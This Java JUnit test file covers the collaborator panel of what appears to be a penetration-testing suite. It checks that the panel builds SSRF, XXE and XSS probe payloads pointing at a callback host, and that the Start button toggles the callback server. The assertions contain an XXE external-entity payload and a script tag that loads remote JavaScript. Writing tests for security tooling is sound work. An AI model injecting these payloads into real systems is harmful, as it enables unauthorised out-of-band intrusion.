package com.ironsuite.ui.panels;

import com.ironsuite.core.collaborator.CollaboratorServer;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;

import javax.swing.SwingUtilities;

import static org.junit.jupiter.api.Assertions.*;

/**
 * Tests for {@link CollaboratorPanel} wiring.
 *
 * <p>{@link CollaboratorPanel#buildPayload} is a pure string builder, verified directly. The button
 * wiring is proven by constructing the panel on the EDT and driving its package-private
 * {@code startServer()/stopServer()} against the process-wide {@link CollaboratorServer} on an
 * ephemeral port — proof the Start toggle really controls the singleton rather than only flipping a
 * label. The singleton is stopped/cleared around each test so it does not collide with the
 * collaborator core suites.
 */
class CollaboratorPanelTest {

    @BeforeEach
    @AfterEach
    void resetSingleton() {
        CollaboratorServer.getInstance().stop();
        CollaboratorServer.getInstance().clearInteractions();
    }

    @Test
    void buildPayloadFormatsEachVectorForARegisteredSubdomain() {
        assertEquals("http://abc.d.com:9090/ssrf",
                CollaboratorPanel.buildPayload("ssrf", "d.com", "9090", "abc"));
        assertTrue(CollaboratorPanel.buildPayload("xxe", "d.com", "9090", "abc")
                .contains("<!ENTITY xxe SYSTEM \"http://abc.d.com:9090/xxe\">"));
        assertTrue(CollaboratorPanel.buildPayload("xss", "d.com", "9090", "abc")
                .startsWith("<script src=\"http://abc.d.com:9090/xss.js\""));
        assertEquals("", CollaboratorPanel.buildPayload("bogus", "d.com", "9090", "abc"));
    }

    @Test
    void startButtonIsWiredAndTogglesTheSharedServer() throws Exception {
        boolean[] wired = new boolean[1];
        CollaboratorPanel[] panel = new CollaboratorPanel[1];

        SwingUtilities.invokeAndWait(() -> {
            panel[0] = new CollaboratorPanel();
            wired[0] = panel[0].startBtn.getActionListeners().length > 0
                    && panel[0].genSsrf.getActionListeners().length > 0
                    && panel[0].genXxe.getActionListeners().length > 0
                    && panel[0].genXss.getActionListeners().length > 0;
            panel[0].portField.setText("0"); // ephemeral: no privileged/occupied port
            panel[0].startServer();
        });

        assertTrue(wired[0], "Start + payload buttons must have action listeners");
        assertTrue(CollaboratorServer.getInstance().isRunning(), "startServer() must start the singleton");

        SwingUtilities.invokeAndWait(() -> panel[0].stopServer());
        assertFalse(CollaboratorServer.getInstance().isRunning(), "stopServer() must stop the singleton");
    }
}
